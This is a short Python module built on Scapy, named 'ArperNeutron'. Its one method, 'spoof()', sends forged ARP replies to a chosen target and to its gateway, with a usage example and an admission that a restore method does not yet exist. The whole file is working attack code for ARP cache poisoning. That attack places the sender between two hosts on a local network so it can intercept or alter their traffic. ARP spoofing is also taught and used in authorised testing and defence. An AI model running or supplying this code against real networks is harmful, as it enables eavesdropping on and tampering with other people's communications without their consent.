from scapy.all import ARP, send, Ether

class ArperNeutron:
    
    """
    Module for methods to send forged ARP packets.
    
    At the moment there is one method: 'spoof()' without 'restore()', but method 'restore()' will appear soon.
    """
    
    @staticmethod
    def spoof(target: str, gateway: str, iface: str = None) -> None:
        
        """
        Sends ARP spoofing packets to a target and the gateway.
        
        Args:
          target (str): ip address of the target
          gateway (str): ip address of the gateway (router)
          iface (str): network interface name (example: 'wlan0', 'eth0'), but default iface = None
          
        Example:
          ArperNeutron.spoof('192.168.1.10', '192.168.1.1', iface='eth0')

        Return:
          None
        """
        
        packet_target = ARP(op=2, pdst=target, hwdst='ff:ff:ff:ff:ff:ff', psrc=gateway)
        packet_gateway = ARP(op=2, pdst=gateway, hwdst='ff:ff:ff:ff:ff:ff', psrc=target)
        send(packet_target, iface=iface, verbose=False)
        send(packet_gateway, iface=iface, verbose=False)
        